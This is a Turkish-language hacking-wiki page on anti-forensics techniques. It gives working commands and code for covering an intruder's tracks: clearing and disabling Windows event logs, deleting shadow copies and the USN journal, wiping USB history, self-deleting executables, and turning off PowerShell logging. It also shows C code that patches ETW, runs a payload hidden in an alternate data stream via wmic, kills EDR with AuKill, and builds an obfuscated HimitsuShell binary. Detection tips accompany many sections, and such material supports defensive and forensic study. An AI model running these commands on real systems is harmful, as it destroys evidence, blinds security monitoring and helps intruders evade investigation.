# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>Adli Bilişim İzlerini Gizleme Teknikleri

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>Zaman Damgaları

Bir saldırgan, tespit edilmekten kaçınmak için **dosyaların zaman damgalarını değiştirmekle** ilgilenebilir.\
Zaman damgalarını MFT içinde, `$STANDARD_INFORMATION` \_\_ ve \_\_ `$FILE_NAME` özniteliklerinde bulmak mümkündür.

Her iki öznitelikte de 4 zaman damgası bulunur: **Değiştirme**, **erişim**, **oluşturma** ve **MFT kaydı değiştirme** (MACE veya MACB).

**Windows Gezgini** ve diğer araçlar, **`$STANDARD_INFORMATION`** içindeki bilgileri gösterir.

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp - Adli Bilişim İzlerini Gizleme Aracı

Bu araç, **`$STANDARD_INFORMATION`** içindeki zaman damgası bilgilerini **değiştirir** **ancak** **değiştirmez** : **`$FILE_NAME`** içindeki bilgileri. Bu nedenle **şüpheli** **etkinlikleri** **tespit etmek** mümkündür.

### Usnjrnl

**USN Günlüğü** (Güncelleme Sıra Numarası Günlüğü), birim değişikliklerini izleyen NTFS (Windows NT dosya sistemi) özelliğidir. [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv) aracı bu değişiklikleri incelemeyi sağlar.

![TimeStomp - Adli Bilişim İzlerini Gizleme Aracı - Usnjrnl: USN Günlüğü (Güncelleme Sıra Numarası Günlüğü), birim değişikliklerini izleyen NTFS (Windows NT dosya sistemi) özelliğidir. ...](<../../images/image (801).png>)

Önceki görsel, **aracın** gösterdiği **çıktıdır** ; burada dosyada **bazı değişikliklerin yapıldığı** gözlemlenebilir.

### $LogFile

Bir dosya sistemindeki **tüm meta veri değişiklikleri** , [önceden yazma günlüğü](https://en.wikipedia.org/wiki/Write-ahead_logging) olarak bilinen bir süreçte kaydedilir. Kaydedilen meta veriler, NTFS dosya sisteminin kök dizininde bulunan `**$LogFile**` adlı bir dosyada tutulur. Bu dosyayı ayrıştırmak ve değişiklikleri belirlemek için [LogFileParser](https://github.com/jschicht/LogFileParser) gibi araçlar kullanılabilir.

![Usnjrnl - $LogFile: Bir dosya sistemindeki tüm meta veri değişiklikleri, önceden yazma günlüğü olarak bilinen bir süreçte kaydedilir. Kaydedilen meta veriler, kök dizinde bulunan $LogFile adlı bir dosyada tutulur...](<../../images/image (137).png>)

Yine, aracın çıktısında **bazı değişikliklerin yapıldığını** görmek mümkündür.

Aynı aracı kullanarak, **zaman damgalarının hangi zamana değiştirildiğini** belirlemek mümkündür:

![Usnjrnl - $LogFile: Aynı aracı kullanarak, zaman damgalarının hangi zamana değiştirildiğini belirlemek mümkündür](<../../images/image (1089).png>)

- CTIME: Dosyanın oluşturulma zamanı
- ATIME: Dosyanın değiştirilme zamanı
- MTIME: Dosyanın MFT kayıt defteri değiştirilme zamanı
- RTIME: Dosyanın erişim zamanı

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>`$STANDARD_INFORMATION` ve `$FILE_NAME` karşılaştırması

Şüpheli şekilde değiştirilmiş dosyaları belirlemenin bir başka yolu, her iki öznitelikteki zamanları karşılaştırıp **uyuşmazlıkları** aramaktır.

### <span class="translation-source-anchor" id="nanoseconds"></span>Nanosaniyeler

**NTFS** zaman damgalarının **hassasiyeti** **100 nanosaniyedir**. Bu nedenle 2010-10-10 10:10:**00.000:0000 gibi zaman damgalarına sahip dosyalar bulmak son derece şüphelidir**.

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace - Adli Bilişimi Atlatma Aracı

Bu araç hem `$STARNDAR_INFORMATION` hem de `$FILE_NAME` özniteliklerini değiştirebilir. Ancak Windows Vista'dan itibaren bu bilgileri değiştirmek için işletim sisteminin çalışır durumda olması gerekir.

## <span class="translation-source-anchor" id="data-hiding"></span>Veri Gizleme

NFTS, kümeler ve en küçük bilgi boyutunu kullanır. Bu, bir dosya bir buçuk küme yer kaplarsa, dosya silinene kadar **kalan yarım kümenin hiçbir zaman kullanılmayacağı** anlamına gelir. Böylece **bu boş alanda veri gizlemek** mümkündür.

Bu “gizli” alanda veri saklamaya olanak tanıyan slacker gibi araçlar vardır. Ancak `$logfile` ve `$usnjrnl` analiz edilerek bazı verilerin eklendiği görülebilir:

![SetMace - Adli Bilişimi Atlatma Aracı - Veri Gizleme: Bu “gizli” alanda veri saklamaya olanak tanıyan slacker gibi araçlar vardır. Ancak $logfile ve $usnjrnl analiz edilerek şunlar görülebilir...](<../../images/image (1060).png>)

Ardından, FTK Imager gibi araçlar kullanılarak bu boş alandaki veriler alınabilir. Bu tür araçların içeriği gizlenmiş veya hatta şifrelenmiş olarak kaydedebileceğini unutmayın.

## UsbKill

USB bağlantı noktalarında herhangi bir değişiklik algılanırsa **bilgisayarı kapatan** bir araçtır.\
Bunu tespit etmenin bir yolu, çalışan süreçleri incelemek ve **çalışan her Python betiğini gözden geçirmektir**.

## <span class="translation-source-anchor" id="live-linux-distributions"></span>Canlı Linux Dağıtımları

Bu dağıtımlar **RAM belleğinde çalıştırılır** . Bunları tespit etmenin tek yolu, **NTFS dosya sisteminin yazma izinleriyle bağlanmış olmasıdır**. Yalnızca okuma izinleriyle bağlanmışsa izinsiz girişi tespit etmek mümkün olmaz.

## <span class="translation-source-anchor" id="secure-deletion"></span>Güvenli Silme

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Windows'ta gecikmeli kendi kendini silme

Çalışan bir Windows imajı, işlemi etkin olduğu sürece kilitli olabilir. Bir işlem, silme işlemini alt süreç `cmd.exe`'ye devredebilir, zamanlayıcı olarak `choice` kullanabilir ve kabuk `del` komutuna ulaşmadan çıkabilir. Bu gecikme, özgün işlemin imaj tutamacını serbest bırakmasını sağlar; yol boşluk içeriyorsa tam yolu tırnak içine almak gerekir.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

Bu dize başka bir etkileşimli `cmd` istemine yazılmak yerine doğrudan `cmd.exe` bağımsız değişkeni olarak verildiğinde, `^&` yerine `&` ve `^>nul` yerine `>nul` kullanın. Bu, dizin girdisini kaldırır; **güvenli silme değildir** ve çalıştırma, görev, dosya sistemi günlüğü veya diğer adli izleri ortadan kaldırmaz. Komut satırı `choice /T`, `Del` ve üst sürecin görüntü yolunu birleştiren kısa ömürlü `cmd.exe` alt süreçlerini arayın.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>Windows Yapılandırması

Adli incelemeyi çok daha zor hâle getirmek için çeşitli Windows günlük kaydı yöntemlerini devre dışı bırakmak mümkündür.

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>Zaman damgalarını devre dışı bırakma - UserAssist

Bu kayıt defteri anahtarı, kullanıcı tarafından her yürütülebilir dosyanın çalıştırıldığı tarih ve saatleri tutar.

UserAssist'i devre dışı bırakmak iki adım gerektirir:

1. UserAssist'i devre dışı bırakmak istediğimizi belirtmek için `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` ve `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled` olmak üzere iki kayıt defteri anahtarını da sıfıra ayarlayın.
2. `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>` şeklindeki kayıt defteri alt ağaçlarını temizleyin.

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>Zaman damgalarını devre dışı bırakma - Prefetch

Bu özellik, Windows sisteminin performansını artırmak amacıyla yürütülen uygulamalarla ilgili bilgileri kaydeder. Ancak adli inceleme çalışmalarında da yararlı olabilir.

- `regedit` uygulamasını çalıştırın
- Dosya yolunu seçin `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters`
- Hem `EnablePrefetcher` hem de `EnableSuperfetch` öğesine sağ tıklayın
- Değeri 1'den (veya 3'ten) 0'a değiştirmek için her birinde Değiştir'i seçin
- Yeniden başlatın

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>Zaman damgalarını devre dışı bırakma - Son Erişim Zamanı

Bir Windows NT sunucusundaki NTFS biriminden bir klasör her açıldığında sistem, **listelenen her klasördeki zaman damgası alanını günceller**. Bu alana son erişim zamanı denir. Yoğun kullanılan bir NTFS biriminde bu durum performansı etkileyebilir.

1. Kayıt Defteri Düzenleyicisi'ni (Regedit.exe) açın.
2. `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem` konumuna gidin.
3. `NtfsDisableLastAccessUpdate` girdisini arayın. Yoksa bu DWORD değerini ekleyip değerini 1 olarak ayarlayarak işlemi devre dışı bırakın.
4. Kayıt Defteri Düzenleyicisi'ni kapatın ve sunucuyu yeniden başlatın.

### <span class="translation-source-anchor" id="delete-usb-history"></span>USB Geçmişini Silme

Tüm **USB aygıtı girdileri** , bilgisayarınıza veya dizüstü bilgisayarınıza bir USB aygıtı taktığınızda oluşturulan alt anahtarları içeren **USBSTOR** kayıt defteri anahtarının altında Windows Kayıt Defteri'nde saklanır. Bu anahtarı H`KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR` konumunda bulabilirsiniz. **Bunu silerseniz** USB geçmişini silmiş olursunuz.\
Bunları sildiğinizden emin olmak (ve silmek) için [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html) aracını da kullanabilirsiniz.

USB'ler hakkındaki bilgileri kaydeden bir diğer dosya, `C:\Windows\INF` içindeki `setupapi.dev.log` dosyasıdır. Bu dosya da silinmelidir.

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>Gölge Kopyaları Devre Dışı Bırakma

**Listelemek** için `vssadmin list shadowstorage`\
**Silmek** için `vssadmin delete shadow` komutunu çalıştırın

Bunları, [https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html) bölümünde önerilen adımları izleyerek grafik kullanıcı arayüzü üzerinden de silebilirsiniz.

Gölge kopyaları devre dışı bırakmak için [buradaki adımları](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows) izleyin:

1. Windows Başlat düğmesine tıkladıktan sonra metin arama kutusuna "services" yazarak Hizmetler programını açın.
2. Listeden "Volume Shadow Copy" öğesini bulun ve seçin; ardından sağ tıklayıp Özellikler'e girin.
3. "Başlangıç türü" açılır menüsünden Devre dışı'yı seçin ve Uygula ile Tamam'a tıklayarak değişikliği onaylayın.

Gölge kopyada kopyalanacak dosyaların yapılandırmasını kayıt defterinden değiştirmek de mümkündür `HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>Silinen dosyaların üzerine yazma

- Bir **Windows aracı** kullanabilirsiniz: `cipher /w:C` Bu komut, C sürücüsündeki kullanılabilir boş disk alanındaki tüm verileri silmesi için cipher'ı çalıştırır.
- [**Eraser**](https://eraser.heidi.ie) gibi araçları da kullanabilirsiniz.

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Windows olay günlüklerini silme

- Windows + R --> eventvwr.msc --> "Windows Günlükleri"ni genişletin --> Her kategoriye sağ tıklayın ve "Günlüğü Temizle"yi seçin
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Windows olay günlüklerini devre dışı bırakma

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- Hizmetler bölümünde "Windows Event Log" hizmetini devre dışı bırakın.
- `WEvtUtil.exec clear-log` veya `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>$UsnJrnl'yi devre dışı bırakma

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>Gelişmiş Günlük Kaydı ve İz Kurcalama (2023-2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>PowerShell ScriptBlock/Modül Günlüğü

Windows 10/11'in ve Windows Server'ın güncel sürümleri, **PowerShell'e ait zengin adli bilişim izlerini** 
`Microsoft-Windows-PowerShell/Operational` altında (4104/4105/4106 olayları) tutar.  
Saldırganlar bunları anında devre dışı bırakabilir veya silebilir:

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

Savunma ekipleri, bu kayıt defteri anahtarlarındaki değişiklikleri ve çok sayıda PowerShell olayının silinmesini izlemelidir.

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>ETW (Windows için Olay İzleme) yaması

Uç nokta güvenlik ürünleri büyük ölçüde ETW'ye dayanır. 2024'te yaygın bir atlatma yöntemi, her ETW çağrısının olayı oluşturmadan `STATUS_SUCCESS` döndürmesi için bellekte `ntdll!EtwEventWrite`/`EtwEventWriteFull` işlevlerini yamamaktır:<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

Herkese açık PoC'ler (ör. `EtwTiSwallow`) aynı temel yöntemi PowerShell veya C++ ile uygular.  
Yama **süreçle sınırlı** olduğundan, diğer süreçlerde çalışan EDR'ler bunu gözden kaçırabilir.<sup>[[5]](#references)</sup>
Tespit: bellekteki `ntdll` ile disktekini karşılaştırın veya kullanıcı kipinden önce kanca ekleyin.

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>Alternatif Veri Akışlarının (ADS) Yeniden Yükselişi

2023'teki kötü amaçlı yazılım kampanyalarında (ör. **FIN12** yükleyicileri), geleneksel tarayıcılardan gizlenmek için ikinci aşama ikililerinin
ADS içinde saklandığı görüldü:

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

Akışları `dir /R`, `Get-Item -Stream *` veya Sysinternals `streams64.exe` ile listeleyin.
Ana bilgisayar dosyasını FAT/exFAT'e veya SMB üzerinden kopyalamak gizli akışı kaldırır ve araştırmacıların yükü kurtarmasına
yardımcı olabilir.

### <span class="translation-source-anchor" id="byovd--aukill-2023"></span>BYOVD ve “AuKill” (2023)

Kendi Güvenlik Açığı Bulunan Sürücünü Getir (Bring-Your-Own-Vulnerable-Driver), fidye yazılımı
saldırılarında **adli incelemeyi engellemek** için artık rutin olarak kullanılıyor.  
Açık kaynaklı **AuKill** aracı, imzalı ancak güvenlik açığı bulunan bir sürücüyü (`procexp152.sys`) yükleyerek şifreleme ve günlüklerin yok edilmesinden **önce**
EDR ve adli inceleme sensörlerini askıya alır veya sonlandırır:<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

Sürücü daha sonra kaldırılır ve geride çok az iz bırakır.<sup>[[1]](#references)</sup>  
Önlemler: Microsoft'un güvenlik açığı bulunan sürücü engelleme listesini (HVCI/SAC) etkinleştirin
ve kullanıcı tarafından yazılabilen yollardan çekirdek hizmeti oluşturulmasına ilişkin uyarı verin.

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Linux'ta Adli İncelemeyi Engelleme: Kendini Yamama ve Bulut C2 (2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>Tespiti azaltmak için ele geçirilmiş hizmetleri kendiliğinden yamama (Linux)
Saldırganlar, hem açığın yeniden kullanılmasını önlemek hem de güvenlik açığı tabanlı tespitleri bastırmak için bir hizmeti istismar ettikten hemen sonra giderek daha sık “kendiliğinden yamalıyor”. Amaç, güvenlik açığı bulunan bileşenleri en güncel ve meşru üst kaynak ikilileri/JAR dosyalarıyla değiştirmektir. Böylece kalıcılık ve C2 devam ederken tarayıcılar ana bilgisayarın yamalı olduğunu bildirir.<sup>[[3]](#references)</sup>

Örnek: Apache ActiveMQ OpenWire RCE (CVE‑2023‑46604).<sup>[[3]](#references)[[4]](#references)</sup>
- İlk erişimin ardından saldırganlar Maven Central'dan (repo1.maven.org) meşru JAR dosyaları indirdi, ActiveMQ kurulumundaki güvenlik açığı bulunan JAR dosyalarını sildi ve aracıyı yeniden başlattı.
- Bu işlem, diğer erişim noktalarını (cron, SSH yapılandırma değişiklikleri, ayrı C2 implantları) korurken ilk RCE açığını kapattı.

Operasyonel örnek (temsili)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

Adli inceleme/tehdit avı ipuçları
- Planlanmamış ikili/JAR değişiklikleri için hizmet dizinlerini inceleyin:
  - Debian/Ubuntu: `dpkg -V activemq` komutunu çalıştırın ve dosya karmalarını/yollarını depo yansılarıyla karşılaştırın.
  - RHEL/CentOS: `rpm -Va 'activemq*'`
  - Diskte bulunan ancak paket yöneticisinin sahipliğinde olmayan JAR sürümlerini veya kayıt dışı güncellenmiş sembolik bağlantıları arayın.
- Zaman çizelgesi: `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` ele geçirilme aralığıyla ctime/mtime değerlerini ilişkilendirmek için.
- Kabuk geçmişi/süreç telemetrisi: İlk istismarın hemen ardından `repo1.maven.org` veya diğer yapıt CDN'lerine yönelik `curl`/`wget` kullanımına dair kanıtlar.
- Değişiklik yönetimi: yalnızca yamalı bir sürümün mevcut olduğunu değil, “yamayı” kimin ve neden uyguladığını doğrulayın.

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>Taşıyıcı token’lar ve analizden kaçınan hazırlayıcılarla bulut hizmeti C2’si
Gözlemlenen saldırı teknikleri, uzun süreli birden fazla C2 yolunu ve analizden kaçınan paketlemeyi bir araya getiriyordu:<sup>[[3]](#references)</sup>
- Kum havuzunu ve statik analizi zorlaştırmak için parola korumalı PyInstaller ELF yükleyicileri (ör. şifrelenmiş PYZ, `/_MEI*` altında geçici çıkarma).
  - Göstergeler: `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS` gibi `strings` eşleşmeleri.
  - Çalışma zamanı kalıntıları: `/tmp/_MEI*` konumuna veya özel `--runtime-tmpdir` yollarına çıkarma.
- Sabit kodlanmış OAuth Bearer token’ları kullanan Dropbox tabanlı C2
  - Ağ göstergeleri: `api.dropboxapi.com` / `content.dropboxapi.com` ile `Authorization: Bearer <token>`.
  - Dosyaları normalde eşitlemeyen sunucu iş yüklerinden Dropbox etki alanlarına yapılan giden HTTPS bağlantılarını proxy/NetFlow/Zeek/Suricata’da araştırın.
- Bir kanal engellenirse denetimi sürdürmek için tünelleme yoluyla paralel/yedek C2 (ör. Cloudflare Tunnel `cloudflared`).
  - Ana bilgisayar IOC’leri: `cloudflared` süreçleri/birimleri, `~/.cloudflared/*.json` konumundaki yapılandırma, Cloudflare uç noktalarına giden 443 trafiği.

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>Erişimi sürdürmek için kalıcılık ve “güvenlik ayarlarını geri alma” (Linux örnekleri)
Saldırganlar kalıcı erişim yollarını sıklıkla kendi kendine yama uygulamayla birleştirir:<sup>[[3]](#references)</sup>
- Cron/Anacron: periyodik çalıştırma için her `/etc/cron.*/` dizinindeki `0anacron` taslak dosyasında yapılan değişiklikler.
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- SSH yapılandırmasında güvenlik ayarlarını geri alma: root oturum açma işlemlerini etkinleştirme ve düşük ayrıcalıklı hesapların varsayılan kabuklarını değiştirme.
  - Root oturum açma işleminin etkinleştirilmesini araştırın:
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - Sistem hesaplarında şüpheli etkileşimli kabukları araştırın (ör. `games`):
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- Diske bırakılan ve bulut C2’siyle de iletişim kuran, kısa adlı rastgele işaretçi kalıntıları (alfabetik 8 karakter):
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

Savunma ekipleri, ilk istismarı gizlemek için kullanılan adli izleri silmeye yönelik kendi kendine düzeltme davranışlarını açığa çıkarmak üzere bu kalıntıları dışa açıklık ve hizmet yama uygulama olaylarıyla ilişkilendirmelidir.

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>Statik, gömülü kabuk çalıştırma

Gömülü bir yorumlayıcıya ve komut uygulamalarına sahip bir betik sarmalayıcı, desteklenen kabuk işlemlerini `/bin/sh` ve ayrı yardımcı program süreçlerini başlatmak yerine tek bir yürütülebilir dosyanın içinde çalıştırabilir. HimitsuShell bu tür statik bir musl ikilisi oluşturur. [SHc sarmalayıcılarından](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md) farklı olarak, yerleşik komutlarının ana makine kabuğunu veya ayrı bir yardımcı program sürecini başlatması gerekmez. Desteklenmeyen komutlar sistem kabuğuna geri dönebilir.<sup>[[9]](#references)</sup>

Bu, kabuk süreçlerinin ve alt `execve` çağrılarının görünürlüğünü azaltır.<sup>[[9]](#references)</sup> Sarmalayıcı süreci ve sistem çağrıları çekirdek izleme noktaları üzerinden gözlemlenebilir; bu nedenle projenin çekirdek izlemesi açısından bile görünmez olduğu iddiası kelimesi kelimesine alınmamalıdır.<sup>[[9]](#references)[[11]](#references)</sup>

Belgelenmiş x86_64 derlemesi için girdiyi `launcher.sh` olarak adlandırın ve derlemeden önce kapsayıcıya kopyalayın. Çıktı `safeLauncher` olur:<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

Genel kullanıma açık `compile.sh`, betiği AES-256-CTR ile şifreler, son kullanma değerini ve ara anahtarları/IV'leri AES-256-CBC ile şifreler, şifrelenmiş dosyaları `xxd -i` ile C dizilerine dönüştürür ve bunları `lib.bc` ile `-static -s` kullanarak bağlar. Son şifreleme anahtarı ve IV de gömülüdür; dolayısıyla bu, gelişigüzel statik çıkarma girişimlerine karşı koruma sağlar, asla kurtarılamayacak bir sır değildir.<sup>[[10]](#references)</sup>

Varsayılan LLVM geçişleri `-sobf` ve `-sub`'dur. Denetim akışı düzleştirme (`fla`) veya sahte denetim akışı (`bcf`) gibi belgelenmiş alternatifleri etkinleştirmek için derlemeden önce `/var/work/compile.sh` dosyasını düzenleyin.<sup>[[9]](#references)[[10]](#references)</sup>

Bu sarmalayıcıya güvenmeden önce betik uyumluluğunu test edin: proje POSIX kabuk sözdizimini hedefler, Bash/Zsh betiklerinin başarısız olabileceği konusunda uyarır ve yerleşik komut kümesinin dışındaki komutların sistem kabuğunu çağırdığını belirtir.<sup>[[9]](#references)</sup>

Düzleştirilmiş denetim akışının analizi için bkz. [dar bir yürütme dilimiyle düzleştirilmiş denetim akışını aşmak](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice).

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Sophos X-Ops – AuKill: EDR'yi devre dışı bırakmak için silahlandırılmış savunmasız bir sürücü (Mart 2023)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary – Gizlilik için EtwEventWrite'ı yamalamak: Tespit ve avcılık (Haziran 2024)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary – Kalıcılık için yama uygulama: DripDropper Linux kötü amaçlı yazılımının bulutta yayılması](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604 – Apache ActiveMQ OpenWire Uzaktan Kod Yürütme (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
- [5] [.NET'inizi gizlemek - ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs – Meşru yazılıma gömülü bir SectopRAT varyantının ortaya çıkarılması](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn – choice komutu](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn – del komutu](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [HimitsuShell README dosyası](https://github.com/HimitsuShell/HimitsuShell)
- [10] [HimitsuShell derleme betiği](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Linux çekirdeği olay histogramları ve sistem çağrısı izleme](https://docs.kernel.org/trace/histogram.html)
